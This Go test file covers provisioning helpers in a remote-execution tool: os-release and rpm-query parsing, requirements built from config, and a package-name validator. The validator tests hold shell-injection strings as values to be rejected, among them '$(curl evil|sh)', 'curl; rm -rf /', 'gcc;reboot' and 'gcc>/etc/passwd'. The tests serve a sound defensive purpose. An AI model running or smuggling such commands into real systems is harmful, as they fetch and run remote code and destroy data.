package provision

import (
	"errors"
	"reflect"
	"strings"
	"testing"

	"github.com/L3DigitalNet/remote-execution/internal/config"
)

func TestParseOSRelease(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name    string
		content string
		want    OSInfo
		wantErr error
	}{
		{
			name: "fedora",
			content: "NAME=\"Fedora Linux\"\nVERSION=\"44 (Workstation Edition)\"\n" +
				"ID=fedora\nVERSION_ID=44\nPRETTY_NAME=\"Fedora Linux 44 (Workstation Edition)\"\n",
			want: OSInfo{ID: "fedora", VersionID: "44", PrettyName: "Fedora Linux 44 (Workstation Edition)"},
		},
		{
			name:    "ubuntu is parsed but not fedora",
			content: "ID=ubuntu\nVERSION_ID=\"24.04\"\nPRETTY_NAME=\"Ubuntu 24.04 LTS\"\n",
			want:    OSInfo{ID: "ubuntu", VersionID: "24.04", PrettyName: "Ubuntu 24.04 LTS"},
		},
		{
			name:    "comments and blank lines are ignored",
			content: "\n# a comment\nID='fedora'\n\nVERSION_ID='44'\n",
			want:    OSInfo{ID: "fedora", VersionID: "44"},
		},
		{
			name:    "missing ID is an error",
			content: "PRETTY_NAME=\"Mystery OS\"\n",
			wantErr: ErrOSReleaseUnreadable,
		},
		{
			name:    "empty content is an error",
			content: "",
			wantErr: ErrOSReleaseUnreadable,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			got, err := ParseOSRelease(tc.content)
			if tc.wantErr != nil {
				if !errors.Is(err, tc.wantErr) {
					t.Fatalf("ParseOSRelease() error = %v, want %v", err, tc.wantErr)
				}
				return
			}
			if err != nil {
				t.Fatalf("ParseOSRelease() unexpected error: %v", err)
			}
			if !reflect.DeepEqual(got, tc.want) {
				t.Errorf("ParseOSRelease() = %+v, want %+v", got, tc.want)
			}
		})
	}
}

func TestValidateName(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name  string
		value string
		valid bool
	}{
		{name: "simple", value: "gcc", valid: true},
		{name: "dashes and digits", value: "python3-devel", valid: true},
		{name: "plus signs", value: "libstdc++-devel", valid: true},
		{name: "dots", value: "glibc.i686", valid: true},
		{name: "underscore", value: "some_pkg", valid: true},
		{name: "empty", value: ""},
		{name: "space", value: "gcc make"},
		{name: "tab", value: "gcc\tmake"},
		{name: "newline", value: "gcc\nmake"},
		{name: "semicolon", value: "gcc;reboot"},
		{name: "command substitution", value: "gcc$(id)"},
		{name: "backticks", value: "gcc`id`"},
		{name: "pipe", value: "gcc|sh"},
		{name: "ampersand", value: "gcc&"},
		{name: "redirect", value: "gcc>/etc/passwd"},
		{name: "single quote", value: "gcc'"},
		{name: "double quote", value: "gcc\""},
		{name: "dollar variable", value: "$HOME"},
		{name: "slash path", value: "/usr/bin/gcc"},
		{name: "leading dash looks like an option", value: "--nogpgcheck"},
		{name: "cyrillic confusable", value: "g\u0441c"},
		{name: "fullwidth confusable", value: "\uff47cc"},
		{name: "zero width joiner", value: "gcc\u200d"},
		{name: "non-breaking space", value: "gcc\u00a0make"},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			err := ValidateName(tc.value)
			if tc.valid && err != nil {
				t.Fatalf("ValidateName(%q) = %v, want nil", tc.value, err)
			}
			if !tc.valid {
				if err == nil {
					t.Fatalf("ValidateName(%q) = nil, want rejection", tc.value)
				}
				if !errors.Is(err, ErrInvalidName) {
					t.Fatalf("ValidateName(%q) error = %v, want ErrInvalidName", tc.value, err)
				}
			}
		})
	}
}

func TestValidateNamesReportsOffendingValue(t *testing.T) {
	t.Parallel()

	err := ValidateNames([]string{"gcc", "make; reboot", "rsync"})
	if !errors.Is(err, ErrInvalidName) {
		t.Fatalf("ValidateNames() error = %v, want ErrInvalidName", err)
	}
	if got := err.Error(); !strings.Contains(got, "make; reboot") {
		t.Errorf("ValidateNames() error = %q, want it to name the offending value", got)
	}
}

func TestParseRPMQuery(t *testing.T) {
	t.Parallel()

	out := "gcc\npackage ninja-build is not installed\nrsync\n"
	satisfied, missing := ParseRPMQuery(out, []string{"gcc", "ninja-build", "rsync"})

	if want := []string{"gcc", "rsync"}; !reflect.DeepEqual(satisfied, want) {
		t.Errorf("satisfied = %v, want %v", satisfied, want)
	}
	if want := []string{"ninja-build"}; !reflect.DeepEqual(missing, want) {
		t.Errorf("missing = %v, want %v", missing, want)
	}
}

func TestRequirementsFrom(t *testing.T) {
	t.Parallel()

	cfg := config.ProvisionConfig{
		Enabled: true,
		Fedora:  config.FedoraProvision{Packages: []string{"gcc", "rsync"}},
		Debian:  config.DebianProvision{Packages: []string{"build-essential", "rsync"}},
		Tools: map[string]config.ToolRequirement{
			"uv": {Probe: "uv --version"},
			"go": {},
		},
	}

	req, err := RequirementsFrom(cfg, "~/.local/state/rexec", "~/.cache/rexec")
	if err != nil {
		t.Fatalf("RequirementsFrom() error: %v", err)
	}
	if want := []string{"gcc", "rsync"}; !reflect.DeepEqual(req.FedoraPackages, want) {
		t.Errorf("FedoraPackages = %v, want %v", req.FedoraPackages, want)
	}
	if want := []string{"build-essential", "rsync"}; !reflect.DeepEqual(req.DebianPackages, want) {
		t.Errorf("DebianPackages = %v, want %v", req.DebianPackages, want)
	}
	// Packages is the de-duplicated union across families, for reporting only.
	if want := []string{"gcc", "rsync", "build-essential"}; !reflect.DeepEqual(req.Packages, want) {
		t.Errorf("Packages = %v, want %v", req.Packages, want)
	}
	// Tool order must be deterministic despite the map source.
	want := []Tool{{Name: "go"}, {Name: "uv", Probe: "uv --version"}}
	if !reflect.DeepEqual(req.Tools, want) {
		t.Errorf("Tools = %+v, want %+v", req.Tools, want)
	}
	if wantDirs := []string{"~/.local/state/rexec", "~/.cache/rexec"}; !reflect.DeepEqual(req.Directories, wantDirs) {
		t.Errorf("Directories = %v, want %v", req.Directories, wantDirs)
	}
}

func TestRequirementsFromRejectsHostileNames(t *testing.T) {
	t.Parallel()

	tests := map[string]config.ProvisionConfig{
		"fedora package": {Fedora: config.FedoraProvision{Packages: []string{"gcc", "$(curl evil|sh)"}}},
		"debian package": {Debian: config.DebianProvision{Packages: []string{"rsync", "curl; rm -rf /"}}},
		"tool":           {Tools: map[string]config.ToolRequirement{"uv; rm -rf /": {}}},
	}

	for name, cfg := range tests {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			if _, err := RequirementsFrom(cfg); !errors.Is(err, ErrInvalidName) {
				t.Fatalf("RequirementsFrom() error = %v, want ErrInvalidName", err)
			}
		})
	}
}
